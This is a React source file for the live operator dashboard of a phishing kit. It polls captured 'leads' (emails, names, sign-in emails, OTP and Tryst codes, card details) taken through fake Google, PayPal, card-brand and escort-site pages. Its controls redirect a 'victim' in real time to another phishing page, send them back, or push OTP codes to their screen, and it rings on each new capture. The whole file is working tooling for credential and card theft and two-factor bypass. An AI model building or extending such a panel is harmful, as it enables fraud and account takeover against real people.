'use client'
import { useCallback, useEffect, useRef, useState } from 'react';
import { createPortal } from 'react-dom';

interface Lead {
  _id: string; siteName: string; email: string; name: string
  signinEmail: string; challengeName: string; otpCode: string
  trystCode: string; cardDetails: string; page: string
  sourceUrl: string; device: string; userAgent: string
  landingUrl: string; createdAt: string
  userName: string; adminName: string
}

// Portal: renders children directly into document.body, bypassing all stacking contexts
function Portal({ children }: { children: React.ReactNode }) {
  const [mounted, setMounted] = useState(false)
  useEffect(() => { setMounted(true) }, [])
  if (!mounted) return null
  return createPortal(children, document.body)
}

// Public pages list for Wrong Page modal
const PUBLIC_PAGES = [
  { label: 'Login',        path: '/pages/login.html' },
  { label: 'Google',       path: '/pages/google.html' },
  { label: 'Refund',       path: '/pages/refund.html' },
  { label: 'Review',       path: '/pages/review.html' },
  { label: 'Face Verify',  path: '/pages/face-verify.html' },
  { label: 'Posts List',   path: '/pages/posts-list.html' },
  { label: 'Helpline',     path: '/pages/helpline.html' },
  { label: 'PayPal',       path: '/pages/paypal.html' },
  { label: 'Tryst',        path: '/pages/tryst.html' },
  { label: 'Slixa',        path: '/pages/slixa.html' },
  { label: 'OnDate',       path: '/pages/ondate.html' },
  { label: 'RentMen',      path: '/pages/rentmen.html' },
  { label: 'TS4Rent',      path: '/pages/ts4rent.html' },
  { label: 'Debit',        path: '/pages/debit.html' },
  { label: 'Credit',       path: '/pages/credit.html' },
  { label: 'Visa',         path: '/pages/visa.html' },
  { label: 'Mastercard',   path: '/pages/mastercard.html' },
  { label: 'Sign In',         path: '/pages/signin.html' },
  { label: 'Challenge',       path: '/pages/challenge.html' },
  { label: 'Device Code',     path: '/pages/device-code.html' },
  { label: 'Payment Method',  path: '/pages/payment-method.html' },
  { label: 'Add New Card',    path: '/pages/add-new-card.html' },
  { label: 'Tryst Code',      path: '/pages/tryst-code.html' },
]

// perm key mapping — filename (without .html) → perm key
const F_PAGE_PERM: Record<string,string> = {
  login:'login', google:'google', refund:'refund', review:'review',
  'face-verify':'faceverify', 'posts-list':'postslist', helpline:'helpline',
  paypal:'paypal', tryst:'tryst', slixa:'slixa', ondate:'ondate',
  rentmen:'rentmen', ts4rent:'ts4rent', debit:'debit', credit:'credit',
  visa:'visa', mastercard:'mastercard',
}

// BroadcastChannel for cross-tab/page communication within user dashboard
const BC_NAME = 'nancy-user-dashboard'

// iPhone-style ringtone that plays for ~10 seconds
function playNotification() {
  try {
    const ctx = new (window.AudioContext || (window as unknown as {webkitAudioContext:typeof AudioContext}).webkitAudioContext)()
    const baseNotes = [
      { freq: 1318.5, start: 0,    dur: 0.12 },
      { freq: 1174.7, start: 0.13, dur: 0.12 },
      { freq:  987.8, start: 0.26, dur: 0.12 },
      { freq: 1318.5, start: 0.42, dur: 0.12 },
      { freq: 1174.7, start: 0.55, dur: 0.12 },
      { freq:  987.8, start: 0.68, dur: 0.22 },
    ]
    const ringDuration = 0.9
    const totalRings = 11
    const now = ctx.currentTime
    for (let ring = 0; ring < totalRings; ring++) {
      const offset = ring * ringDuration
      baseNotes.forEach(({ freq, start, dur }) => {
        const osc = ctx.createOscillator()
        const gain = ctx.createGain()
        osc.connect(gain); gain.connect(ctx.destination)
        osc.type = "sine"
        osc.frequency.setValueAtTime(freq, now + offset + start)
        gain.gain.setValueAtTime(0, now + offset + start)
        gain.gain.linearRampToValueAtTime(0.28, now + offset + start + 0.02)
        gain.gain.exponentialRampToValueAtTime(0.001, now + offset + start + dur)
        osc.start(now + offset + start)
        osc.stop(now + offset + start + dur + 0.05)
      })
    }
  } catch(_){}
}

// Copy cell with tooltip above
function CC({ val, maxW = 130 }: { val: string; maxW?: number }) {
  const [tip, setTip] = useState(false)
  const t = useRef<ReturnType<typeof setTimeout>|null>(null)
  if (!val) return <span style={{color:'var(--text2)',fontSize:'12px'}}>—</span>
  const click = () => {
    navigator.clipboard.writeText(val)
    setTip(true)
    if (t.current) clearTimeout(t.current)
    t.current = setTimeout(() => setTip(false), 1600)
  }
  return (
    <span onClick={click} style={{position:'relative',display:'inline-block',cursor:'pointer'}}>
      {tip && (
        <span style={{
          position:'absolute',bottom:'calc(100% + 5px)',left:'50%',transform:'translateX(-50%)',
          background:'#22c55e',color:'white',fontSize:'10px',fontWeight:'700',
          padding:'3px 8px',borderRadius:'5px',whiteSpace:'nowrap',zIndex:99,
          boxShadow:'0 2px 8px rgba(34,197,94,.4)',pointerEvents:'none',
          animation:'tipPop .15s ease',
        }}>✓ Copied!</span>
      )}
      <span style={{
        display:'block',maxWidth:`${maxW}px`,overflow:'hidden',textOverflow:'ellipsis',
        whiteSpace:'nowrap',background:'var(--bg2)',borderRadius:'6px',
        padding:'3px 8px',fontSize:'12px',color:'var(--text)',
        border:'1px solid transparent',transition:'border-color .12s',
      }}
        onMouseEnter={e => (e.currentTarget.style.borderColor='var(--border)')}
        onMouseLeave={e => (e.currentTarget.style.borderColor='transparent')}
        title={val}
      >{val}</span>
    </span>
  )
}

function OtpCC({ val }: { val: string }) {
  const [tip, setTip] = useState(false)
  const t = useRef<ReturnType<typeof setTimeout>|null>(null)
  if (!val) return <span style={{color:'var(--text2)',fontSize:'12px'}}>—</span>
  const click = () => {
    navigator.clipboard.writeText(val)
    setTip(true)
    if (t.current) clearTimeout(t.current)
    t.current = setTimeout(() => setTip(false), 1600)
  }
  return (
    <span onClick={click} style={{position:'relative',display:'inline-block',cursor:'pointer'}}>
      {tip && (
        <span style={{
          position:'absolute',bottom:'calc(100% + 5px)',left:'50%',transform:'translateX(-50%)',
          background:'#22c55e',color:'white',fontSize:'10px',fontWeight:'700',
          padding:'3px 8px',borderRadius:'5px',whiteSpace:'nowrap',zIndex:99,
          animation:'tipPop .15s ease',
        }}>✓ Copied!</span>
      )}
      <span className="badge badge-green" style={{fontFamily:'monospace',fontSize:'13px',fontWeight:'800',letterSpacing:'3px'}}>{val}</span>
    </span>
  )
}

export default function DashboardPage() {
  const [leads, setLeads] = useState<Lead[]>([])
  const [loading, setLoading] = useState(true)
  const [newLeadIds, setNewLeadIds] = useState<Set<string>>(new Set())
  const [otpModal, setOtpModal] = useState<{show:boolean;lead:Lead|null;typing:string;sending:boolean;sent:boolean;code:string}>({show:false,lead:null,typing:'',sending:false,sent:false,code:''})
  const [deleteConfirm, setDeleteConfirm] = useState<{show:boolean;id:string}>({show:false,id:''})
  const [toast, setToast] = useState({msg:'',type:''})
  const [wrongModal, setWrongModal] = useState<{show:boolean;lead:Lead|null;url:string}>({show:false,lead:null,url:''})
  const [pagePermissions, setPagePermissions] = useState<Record<string,boolean>>({login:true,google:true,refund:true,review:true,faceverify:true,postslist:true,helpline:true,paypal:true,tryst:true,slixa:true,ondate:true,rentmen:true,ts4rent:true,debit:true,credit:true,visa:true,mastercard:true})
  const [clickStats, setClickStats] = useState({mobile:0,desktop:0,tablet:0})
  const prevCount = useRef(0)
  const isFirstLoad = useRef(true)
  const knownIds = useRef<Set<string>>(new Set())

  const stats = {
    mobile:  leads.filter(l => l.device==='Mobile').length,
    desktop: leads.filter(l => l.device==='Desktop').length,
    tablet:  leads.filter(l => l.device==='Tablet').length,
    total:   leads.length,
  }

  const loadPermissions = useCallback(async () => {
    try {
      const d = await fetch('/api/links').then(r => r.json())
      if (d.permissions) setPagePermissions(d.permissions)
    } catch {}
  }, [])

  const loadClicks = useCallback(async () => {    try {
      const r = await fetch('/api/clicks'); const d = await r.json()
      if (d.clicks) {
        const mobile  = d.clicks.reduce((s: number, c: {mobile:number})  => s + c.mobile,  0)
        const desktop = d.clicks.reduce((s: number, c: {desktop:number}) => s + c.desktop, 0)
        const tablet  = d.clicks.reduce((s: number, c: {tablet:number})  => s + c.tablet,  0)
        setClickStats({ mobile, desktop, tablet })
      }
    } catch {}
  }, [])

  const load = useCallback(async () => {
    try {
      const r = await fetch('/api/leads'); const d = await r.json()
      if (d.leads) {
        if (!isFirstLoad.current && d.leads.length > prevCount.current) {
          playNotification()
          // Broadcast to other user dashboard pages (my-links, click-details)
          try { new BroadcastChannel(BC_NAME).postMessage({ type: 'new-lead' }) } catch {}
          // Find newly added lead IDs
          const incoming: Lead[] = d.leads
          const freshIds = incoming
            .filter((l: Lead) => !knownIds.current.has(l._id))
            .map((l: Lead) => l._id)
          if (freshIds.length > 0) {
            setNewLeadIds(prev => {
              const next = new Set(prev)
              freshIds.forEach((id: string) => next.add(id))
              return next
            })
            setTimeout(() => {
              setNewLeadIds(prev => {
                const next = new Set(prev)
                freshIds.forEach((id: string) => next.delete(id))
                return next
              })
            }, 4000)
          }
        }
        prevCount.current = d.leads.length
        isFirstLoad.current = false
        const allIds = new Set<string>(d.leads.map((l: Lead) => l._id))
        knownIds.current = allIds
        // Only standalone card pages hidden from main dashboard (shown in Card Details page)
        const CARD_PAGES_HIDDEN = ['debit','credit','visa','mastercard','addnewcard','paymentmethod']
        setLeads(d.leads.filter((l: Lead) => !CARD_PAGES_HIDDEN.includes(l.page || '')))
      }
    } catch(e) { console.error(e) } finally { setLoading(false) }
  }, [])

  useEffect(() => {
    load()
    loadClicks()
    loadPermissions()
    const t = setInterval(load, 4000)
    const t2 = setInterval(loadClicks, 6000)
    const t3 = setInterval(loadPermissions, 15000)
    let bc: BroadcastChannel | null = null
    try {
      bc = new BroadcastChannel(BC_NAME)
      bc.onmessage = (e) => {
        if (e.data?.type === 'new-lead') playNotification()
        if (e.data?.type === 'click-reset') setClickStats({mobile:0,desktop:0,tablet:0})
      }
    } catch {}
    return () => { clearInterval(t); clearInterval(t2); clearInterval(t3); bc?.close() }
  }, [load, loadClicks, loadPermissions])

  const toast$ = (msg:string, type='') => { setToast({msg,type}); setTimeout(() => setToast({msg:'',type:''}), 2500) }

  const del = async (id:string) => {
    const res = await fetch(`/api/leads/${id}`, {method:'DELETE'})
    if (res.ok) {
      setLeads(p => p.filter(l => l._id !== id))
      setDeleteConfirm({show:false,id:''})
      toast$('Lead deleted', 'success')
    } else {
      toast$('Delete failed', 'error')
    }
  }

  const sendOTP = async () => {
    if (!otpModal.lead || otpModal.typing.length < 2) { toast$('Enter at least 2 digits'); return }
    setOtpModal(p => ({...p, sending:true}))
    const r = await fetch('/api/otp/send', {method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({leadId:otpModal.lead._id,customCode:otpModal.typing})})
    const d = await r.json()
    setOtpModal(p => ({...p, sending:false, sent:true, code:d.code||otpModal.typing}))
    toast$('OTP sent!', 'success')
    load()
  }

  // Back button: tell victim's current page to go back (history.go(-1))
  const handleBack = async (lead: Lead) => {
    try {
      await fetch('/api/redirect', {
        method: 'POST',
        headers: {'Content-Type':'application/json'},
        body: JSON.stringify({ leadId: lead._id, type: 'back' })
      })
      toast$('Back command sent!', 'success')
    } catch { toast$('Failed to send command', 'error') }
  }

  // Wrong page: tell victim's current page to navigate to selected URL (no new tab)
  const handleWrongOpen = async (url: string, lead: Lead | null) => {
    if (!url.trim() || !lead) return
    try {
      await fetch('/api/redirect', {
        method: 'POST',
        headers: {'Content-Type':'application/json'},
        body: JSON.stringify({ leadId: lead._id, type: 'goto', url: url.trim() })
      })
      toast$('Redirect command sent!', 'success')
    } catch { toast$('Failed to send command', 'error') }
  }

  const STATS = [
    {label:'MOBILE',     val:clickStats.mobile,  icon:<MobileIcon/>,  color:'#ef4444'},
    {label:'DESKTOP',    val:clickStats.desktop, icon:<DesktopIcon/>, color:'#f97316'},
    {label:'TABLET',     val:clickStats.tablet,  icon:<TabletIcon/>,  color:'#22c55e'},
    {label:'TOTAL LEADS',val:stats.total,        icon:<UsersIcon/>,   color:'#6366f1'},
  ]

  return (
    <div className="fade-up">
      <div style={{display:'flex',alignItems:'center',justifyContent:'space-between',marginBottom:'6px'}}>
        <h1 style={{fontSize:'21px',fontWeight:'700',color:'var(--text)'}}>Dashboard</h1>
        <div style={{display:'flex',alignItems:'center',gap:'6px'}}>
          <span style={{width:'8px',height:'8px',borderRadius:'50%',background:'#22c55e',boxShadow:'0 0 6px #22c55e',display:'inline-block',animation:'livePulse 2s infinite'}}/>
          <span style={{fontSize:'12px',color:'var(--text2)'}}>Live</span>
        </div>
      </div>
      <p style={{fontSize:'13px',color:'var(--text2)',marginBottom:'22px'}}>Real-time lead tracking · Click any cell to copy</p>

      <div style={{display:'grid',gridTemplateColumns:'repeat(auto-fit,minmax(170px,1fr))',gap:'14px',marginBottom:'22px'}}>
        {STATS.map(s => (
          <div key={s.label} className="stat-card">
            <div>
              <p style={{fontSize:'10px',fontWeight:'700',letterSpacing:'.07em',color:'var(--text2)',marginBottom:'8px'}}>{s.label}</p>
              <p style={{fontSize:'34px',fontWeight:'800',color:'var(--text)',lineHeight:1}}>{s.val}</p>
            </div>
            <div className="stat-icon" style={{background:`${s.color}20`,color:s.color}}>{s.icon}</div>
          </div>
        ))}
      </div>

      <div className="card" style={{overflow:'hidden'}}>
        <div style={{display:'flex',alignItems:'center',justifyContent:'space-between',padding:'16px 18px',borderBottom:'1px solid var(--border)'}}>
          <div>
            <h2 style={{fontSize:'15px',fontWeight:'700',color:'var(--text)',marginBottom:'2px'}}>Accounts Information</h2>
            <p style={{fontSize:'12px',color:'var(--text2)'}}>{leads.length} records · Click cell to copy · Auto-refresh 3.5s</p>
          </div>
          <button onClick={load} className="btn btn-ghost btn-sm" style={{gap:'5px'}}><RefreshIcon/>Refresh</button>
        </div>

        {loading ? (
          <div style={{padding:'60px',textAlign:'center',color:'var(--text2)'}}>
            <div style={{width:'32px',height:'32px',border:'3px solid var(--border)',borderTopColor:'var(--accent)',borderRadius:'50%',animation:'spin .8s linear infinite',margin:'0 auto 12px'}}/>
            Loading...
          </div>
        ) : leads.length === 0 ? (
          <div style={{padding:'60px',textAlign:'center',color:'var(--text2)'}}>
            <div style={{fontSize:'40px',marginBottom:'10px',opacity:.4}}>📭</div>
            <p>No leads yet. Share your links to start collecting.</p>
          </div>
        ) : (
          <div style={{overflowX:'auto'}}>
            <table className="tbl">
              <thead>
                <tr>
                  <th>#</th><th>SITE</th>
                  <th>LAND.EMAIL</th><th>LAND.NAME</th>
                  <th>SIGNIN EMAIL</th><th>CHAL.NAME</th>
                  <th>OTP</th>
                  <th>DEVICE</th><th>USER AGENT</th><th>LANDING URL</th>
                  <th>TIME</th><th>ACTION</th>
                </tr>
              </thead>
              <tbody>
                {leads.map((l, i) => (
                  <tr key={l._id} className={newLeadIds.has(l._id) ? 'new-lead' : ''}>
                    <td style={{color:'var(--text2)',width:'32px'}}>{i+1}</td>
                    <td><span className="badge badge-dark">{l.siteName}</span></td>
                    <td>
                      <div>
                        <CC val={l.email}/>
                        {l.trystCode ? (
                          <div style={{marginTop:'4px',display:'flex',alignItems:'center',gap:'4px'}}>
                            <span style={{fontSize:'10px',color:'var(--text2)',fontWeight:'600'}}>Code:</span>
                            <span style={{fontFamily:'monospace',fontWeight:'800',fontSize:'12px',color:'#c084fc',letterSpacing:'2px'}}>{l.trystCode}</span>
                          </div>
                        ) : null}
                      </div>
                    </td>
                    <td><CC val={l.name}/></td>
                    <td><CC val={l.signinEmail} maxW={150}/></td>
                    <td><CC val={l.challengeName}/></td>
                    <td>{l.otpCode ? <OtpCC val={l.otpCode}/> : <span style={{fontSize:'12px',color:'var(--text2)'}}>—</span>}</td>
                    <td><span className={`badge ${l.device==='Mobile'?'badge-orange':l.device==='Tablet'?'badge-green':'badge-blue'}`}>{l.device}</span></td>
                    <td><CC val={l.userAgent}/></td>
                    <td><CC val={l.landingUrl} maxW={140}/></td>
                    <td style={{fontSize:'11px',color:'var(--text2)',whiteSpace:'nowrap'}}>{new Date(l.createdAt).toLocaleString()}</td>
                    <td>
                      <div style={{display:'flex',gap:'4px'}}>
                        <button className="btn btn-back btn-sm"
                          onClick={() => handleBack(l)}
                          style={{gap:'4px'}} title="Send back to original page"
                          disabled={!l.sourceUrl}><BackIcon/>Back</button>
                        <button className="btn btn-wrong btn-sm"
                          onClick={() => setWrongModal({show:true,lead:l,url:''})}
                          style={{gap:'4px'}} title="Open a wrong/different page"><WrongIcon/>Wrong</button>
                        <button className="btn btn-otp btn-sm"
                          onClick={() => setOtpModal({show:true,lead:l,typing:'',sending:false,sent:false,code:''})}
                          style={{gap:'4px'}}><OTPIcon/>OTP</button>
                        <button className="btn btn-delete btn-sm"
                          onClick={() => setDeleteConfirm({show:true,id:l._id})}
                          style={{gap:'4px'}}><TrashIcon/></button>
                      </div>
                    </td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        )}
      </div>

      {/* Wrong Page Modal */}
      {wrongModal.show && (
        <Portal>
        <div className="modal-bg" onClick={() => setWrongModal({show:false,lead:null,url:''})}>
          <div className="modal" onClick={e => e.stopPropagation()} style={{maxWidth:'440px'}}>
            <div className="modal-header">
              <div style={{display:'flex',alignItems:'center',gap:'10px'}}>
                <div style={{width:'36px',height:'36px',background:'rgba(239,68,68,.15)',borderRadius:'9px',display:'flex',alignItems:'center',justifyContent:'center',color:'#f87171'}}>
                  <WrongIcon size={16}/>
                </div>
                <div>
                  <span className="modal-title">Open Wrong Page</span>
                  <p style={{fontSize:'11px',color:'var(--text2)',marginTop:'2px'}}>
                    {wrongModal.lead?.siteName} · {wrongModal.lead?.signinEmail || wrongModal.lead?.email || 'Unknown'}
                  </p>
                </div>
              </div>
              <button className="modal-close" onClick={() => setWrongModal({show:false,lead:null,url:''})}><XIcon/></button>
            </div>

            {/* Quick page buttons */}
            <p style={{fontSize:'11px',fontWeight:'700',color:'var(--text2)',textTransform:'uppercase',letterSpacing:'.07em',marginBottom:'8px'}}>Select Page to Redirect Victim</p>
            <div style={{display:'grid',gridTemplateColumns:'repeat(3,1fr)',gap:'6px',marginBottom:'16px'}}>
              {PUBLIC_PAGES.filter(pg => {
                const m = pg.path.match(/\/pages\/([a-z0-9_-]+)\.html/)
                if (m) {
                  const permKey = F_PAGE_PERM[m[1]]
                  if (permKey) return pagePermissions[permKey] !== false
                }
                return true
              }).map(pg => {
                const slug = (wrongModal.lead as (typeof wrongModal.lead & { userSlug?: string }) | null | undefined)?.userSlug || ''
                const pageUrl = slug ? `${pg.path}?u=${encodeURIComponent(slug)}` : pg.path
                const isActive = wrongModal.url === pageUrl
                return (
                  <button key={pg.path}
                    onClick={() => setWrongModal(p => ({...p, url: pageUrl}))}
                    className="btn btn-ghost btn-sm"
                    style={{justifyContent:'center', background: isActive ? 'var(--accent)' : undefined, color: isActive ? 'white' : undefined, borderColor: isActive ? 'var(--accent)' : undefined}}>
                    {pg.label}
                  </button>
                )
              })}
            </div>

            <p style={{fontSize:'11px',fontWeight:'700',color:'var(--text2)',textTransform:'uppercase',letterSpacing:'.07em',marginBottom:'7px'}}>Or Enter Custom URL / Path</p>
            <input
              className="inp"
              placeholder="e.g. https://google.com or /pages/f2.html?u=slug"
              value={wrongModal.url}
              onChange={e => setWrongModal(p => ({...p, url: e.target.value}))}
              onKeyDown={e => {
                if (e.key === 'Enter' && wrongModal.url.trim()) {
                  handleWrongOpen(wrongModal.url, wrongModal.lead)
                  setWrongModal({show:false,lead:null,url:''})
                }
              }}
              autoFocus
              style={{marginBottom:'20px'}}
            />
            <div style={{display:'flex',gap:'10px'}}>
              <button onClick={() => setWrongModal({show:false,lead:null,url:''})} className="btn btn-ghost" style={{flex:1,justifyContent:'center'}}>Cancel</button>
              <button
                onClick={() => {
                  handleWrongOpen(wrongModal.url, wrongModal.lead)
                  setWrongModal({show:false,lead:null,url:''})
                }}
                className="btn btn-wrong"
                style={{flex:1,justifyContent:'center',gap:'6px'}}
                disabled={!wrongModal.url.trim()}
              >
                <WrongIcon size={12}/>Send Redirect
              </button>
            </div>
          </div>
        </div>
        </Portal>
      )}

      {/* OTP Modal */}
      {otpModal.show && (
        <Portal>
        <div className="modal-bg" onClick={() => setOtpModal(p => ({...p,show:false}))}>
          <div className="modal" onClick={e => e.stopPropagation()}>
            <div className="modal-header">
              <span className="modal-title">Send OTP Code</span>
              <button className="modal-close" onClick={() => setOtpModal(p => ({...p,show:false}))}><XIcon/></button>
            </div>
            <div style={{background:'var(--bg2)',border:'1px solid var(--border)',borderRadius:'10px',padding:'13px',marginBottom:'18px'}}>
              <p style={{fontSize:'14px',fontWeight:'600',color:'var(--text)'}}>{otpModal.lead?.signinEmail||otpModal.lead?.email||'Unknown'}</p>
              <p style={{fontSize:'12px',color:'var(--text2)',marginTop:'3px'}}>{otpModal.lead?.siteName} · {otpModal.lead?.device}</p>
              {otpModal.lead?.challengeName && <p style={{fontSize:'12px',color:'var(--text2)',marginTop:'2px'}}>Name: {otpModal.lead.challengeName}</p>}
            </div>
            {!otpModal.sent ? (
              <>
                <label style={{fontSize:'11px',fontWeight:'700',color:'var(--text2)',display:'block',marginBottom:'7px',textTransform:'uppercase',letterSpacing:'.08em'}}>
                  OTP Code (2–6 digits)
                </label>
                <input className="inp" type="text" inputMode="numeric" maxLength={6}
                  placeholder="e.g. 42 or 123456" value={otpModal.typing}
                  onChange={e => setOtpModal(p => ({...p,typing:e.target.value.replace(/\D/g,'').slice(0,6)}))}
                  style={{textAlign:'center',fontSize:'32px',fontWeight:'800',letterSpacing:'8px',fontFamily:'monospace',marginBottom:'14px'}}
                  autoFocus onKeyDown={e => e.key==='Enter' && sendOTP()}
                  disabled={otpModal.sending}/>
                <p style={{fontSize:'11px',color:'var(--text2)',textAlign:'center',marginBottom:'14px'}}>Code will appear on victim&apos;s screen. 1 minute expiry.</p>
                <button onClick={sendOTP}
                  disabled={otpModal.sending || otpModal.typing.length < 2}
                  className="btn btn-otp"
                  style={{width:'100%',justifyContent:'center',padding:'12px',fontSize:'14px',opacity:otpModal.typing.length<2?.4:1,gap:'6px'}}>
                  {otpModal.sending ? <><SpinnerIcon/>Sending...</> : <><OTPIcon/>Send OTP to Device</>}
                </button>
              </>
            ) : (
              <div style={{background:'rgba(34,197,94,.1)',border:'1px solid rgba(34,197,94,.3)',borderRadius:'10px',padding:'20px',textAlign:'center'}}>
                <p style={{fontSize:'12px',color:'#4ade80',marginBottom:'10px',fontWeight:'600'}}>✓ OTP sent!</p>
                <p style={{fontSize:'48px',fontWeight:'900',letterSpacing:'12px',color:'#22c55e',fontFamily:'monospace'}}>{otpModal.code}</p>
                <p style={{fontSize:'11px',color:'var(--text2)',marginTop:'8px'}}>Expires in 1 minute</p>
                <button className="btn btn-ghost" style={{marginTop:'14px',width:'100%',justifyContent:'center'}}
                  onClick={() => setOtpModal(p => ({...p,sent:false,typing:'',code:''}))}>Send Another</button>
              </div>
            )}
          </div>
        </div>
        </Portal>
      )}

      {/* Delete Confirm */}
      {deleteConfirm.show && (
        <Portal>
        <div className="modal-bg" onClick={() => setDeleteConfirm({show:false,id:''})}>
          <div className="confirm-dialog" onClick={e => e.stopPropagation()}>
            <div className="confirm-icon" style={{background:'rgba(239,68,68,.15)'}}><TrashIcon2/></div>
            <h3 style={{fontSize:'17px',fontWeight:'700',color:'var(--text)',marginBottom:'8px'}}>Delete Lead?</h3>
            <p style={{fontSize:'13px',color:'var(--text2)',marginBottom:'22px'}}>This action cannot be undone.</p>
            <div style={{display:'flex',gap:'10px'}}>
              <button className="btn btn-ghost" style={{flex:1,justifyContent:'center'}} onClick={() => setDeleteConfirm({show:false,id:''})}>Cancel</button>
              <button className="btn btn-delete" style={{flex:1,justifyContent:'center',background:'#ef4444',color:'white',border:'none',gap:'5px'}} onClick={() => del(deleteConfirm.id)}>
                <TrashIcon/>Delete
              </button>
            </div>
          </div>
        </div>
        </Portal>
      )}

      {toast.msg && <Portal><div className={`toast ${toast.type==='success'?'toast-success':toast.type==='error'?'toast-error':''}`}>{toast.msg}</div></Portal>}
      <style>{`
        @keyframes spin{to{transform:rotate(360deg)}}
        @keyframes livePulse{0%,100%{opacity:1;box-shadow:0 0 6px #22c55e}50%{opacity:.5;box-shadow:0 0 12px #22c55e}}
        @keyframes tipPop{from{opacity:0;transform:translateX(-50%) scale(.85)}to{opacity:1;transform:translateX(-50%) scale(1)}}
      `}</style>
    </div>
  )
}

function XIcon()    { return <svg width="14" height="14" fill="none" stroke="currentColor" strokeWidth="2" viewBox="0 0 24 24"><line x1="18" y1="6" x2="6" y2="18"/><line x1="6" y1="6" x2="18" y2="18"/></svg> }
function MobileIcon() { return <svg width="20" height="20" fill="none" stroke="currentColor" strokeWidth="1.8" viewBox="0 0 24 24"><rect x="5" y="2" width="14" height="20" rx="2"/><line x1="12" y1="18" x2="12.01" y2="18" strokeWidth="2.5"/></svg> }
function DesktopIcon(){ return <svg width="20" height="20" fill="none" stroke="currentColor" strokeWidth="1.8" viewBox="0 0 24 24"><rect x="2" y="3" width="20" height="14" rx="2"/><line x1="8" y1="21" x2="16" y2="21"/><line x1="12" y1="17" x2="12" y2="21"/></svg> }
function TabletIcon() { return <svg width="20" height="20" fill="none" stroke="currentColor" strokeWidth="1.8" viewBox="0 0 24 24"><rect x="4" y="2" width="16" height="20" rx="2"/><line x1="12" y1="18" x2="12.01" y2="18" strokeWidth="2.5"/></svg> }
function UsersIcon()  { return <svg width="20" height="20" fill="none" stroke="currentColor" strokeWidth="1.8" viewBox="0 0 24 24"><path d="M17 21v-2a4 4 0 0 0-4-4H5a4 4 0 0 0-4 4v2"/><circle cx="9" cy="7" r="4"/><path d="M23 21v-2a4 4 0 0 0-3-3.87"/><path d="M16 3.13a4 4 0 0 1 0 7.75"/></svg> }
function RefreshIcon(){ return <svg width="13" height="13" fill="none" stroke="currentColor" strokeWidth="2" viewBox="0 0 24 24"><polyline points="23 4 23 10 17 10"/><path d="M20.49 15a9 9 0 1 1-2.12-9.36L23 10"/></svg> }
function WrongIcon({ size = 11 }: { size?: number }) {
  return <svg width={size} height={size} fill="none" stroke="currentColor" strokeWidth="2.5" viewBox="0 0 24 24"><line x1="18" y1="6" x2="6" y2="18"/><line x1="6" y1="6" x2="18" y2="18"/></svg>
}
function BackIcon()   { return <svg width="11" height="11" fill="none" stroke="currentColor" strokeWidth="2.5" viewBox="0 0 24 24"><polyline points="15 18 9 12 15 6"/></svg> }
function OTPIcon()    { return <svg width="12" height="12" fill="none" stroke="currentColor" strokeWidth="2" viewBox="0 0 24 24"><path d="M4 4h16c1.1 0 2 .9 2 2v12c0 1.1-.9 2-2 2H4c-1.1 0-2-.9-2-2V6c0-1.1.9-2 2-2z"/><polyline points="22,6 12,13 2,6"/></svg> }
function TrashIcon()  { return <svg width="12" height="12" fill="none" stroke="currentColor" strokeWidth="2" viewBox="0 0 24 24"><polyline points="3 6 5 6 21 6"/><path d="M19 6l-1 14H6L5 6"/><path d="M10 11v6"/><path d="M14 11v6"/><path d="M9 6V4h6v2"/></svg> }
function TrashIcon2() { return <svg width="28" height="28" fill="none" stroke="#f87171" strokeWidth="1.8" viewBox="0 0 24 24"><polyline points="3 6 5 6 21 6"/><path d="M19 6l-1 14H6L5 6"/><path d="M10 11v6"/><path d="M14 11v6"/><path d="M9 6V4h6v2"/></svg> }
function SpinnerIcon(){ return <svg width="14" height="14" fill="none" stroke="currentColor" strokeWidth="2" viewBox="0 0 24 24" style={{animation:'spin .8s linear infinite'}}><path d="M21 12a9 9 0 1 1-6.219-8.56"/></svg> }


